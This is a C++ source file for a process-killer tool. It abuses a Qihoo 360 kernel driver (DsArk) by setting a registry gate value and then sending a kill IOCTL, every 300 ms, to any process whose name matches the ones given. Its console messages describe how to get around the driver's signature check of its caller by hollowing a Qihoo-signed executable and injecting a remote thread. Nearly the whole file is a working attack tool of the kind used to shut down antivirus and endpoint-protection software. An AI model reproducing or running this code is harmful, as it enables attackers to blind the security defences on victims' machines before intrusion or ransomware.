#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdio>

namespace {
    constexpr DWORD IOCTL_KILL_PROCESS = 0x80863008;
    constexpr const wchar_t* DRIVER_PATH = L"\\\\.\\DsArk";
    constexpr const wchar_t* INIT_KEY_PATH = L"SYSTEM\\CCS\\Services\\360FsFlt";
    constexpr const wchar_t* INIT_VALUE_NAME = L"daboot";

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }

    // The driver only creates its device when
    // HKLM\SYSTEM\CCS\Services\360FsFlt has daboot = REG_DWORD 1.
    bool SetInitGate() {
        DWORD one = 1;
        HKEY hKey = nullptr;
        LONG openResult = RegCreateKeyExW(HKEY_LOCAL_MACHINE, INIT_KEY_PATH, 0, nullptr,
                                          0, KEY_READ | KEY_WRITE, nullptr, &hKey, nullptr);
        if (openResult != ERROR_SUCCESS) {
            return false;
        }
        LONG setResult = RegSetValueExW(hKey, INIT_VALUE_NAME, 0, REG_DWORD,
                                        (const BYTE*)&one, sizeof(one));
        RegCloseKey(hKey);
        return setResult == ERROR_SUCCESS;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;

    if (SetInitGate()) {
        printf("[+] Init gate set: 360FsFlt\\daboot = 1\n");
    } else {
        printf("[-] Failed to set 360FsFlt\\daboot (error %lu). Run as admin.\n", GetLastError());
    }

    HANDLE hDevice = CreateFileW(DRIVER_PATH, GENERIC_READ | GENERIC_WRITE,
                                 FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                                 OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open driver handle. Error: %lu\n", GetLastError());
        printf("[*] DsArk checks the calling image's Authenticode signature against Qihoo\n");
        printf("    root certificates. Bypass with process hollowing: spawn a Qihoo-signed\n");
        printf("    exe with CREATE_SUSPENDED, inject a CreateFileW(\\\\.\\\\DsArk) call via\n");
        printf("    CreateRemoteThread, then DuplicateHandle the device handle into this\n");
        printf("    process.\n");
        return;
    }
    printf("[+] Connected to driver. Monitoring for processes...\n");

    DWORD bytesReturned;

    while (true) {
        bytesReturned = 0;
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            printf("[*] Sending IOCTL 0x80863008 to terminate PID %lu...\n", pid);

            DWORD pid32 = pid;
            BOOL success = DeviceIoControl(hDevice, IOCTL_KILL_PROCESS,
                                           &pid32, sizeof(pid32),
                                           nullptr, 0,
                                           &bytesReturned, nullptr);

            if (!success) {
                printf("[-] DeviceIoControl failed for PID %lu. Error: %lu\n", pid, GetLastError());
            } else {
                printf("[+] Success! IOCTL sent for PID %lu.\n", pid);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    printf("[*] DsArk64 gates the device open behind a custom Authenticode check of the\n");
    printf("    caller's on-disk PE. If opening fails, hollow into a Qihoo-signed exe:\n");
    printf("    CREATE_SUSPENDED + injected CreateFileW + DuplicateHandle of the handle.\n");

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
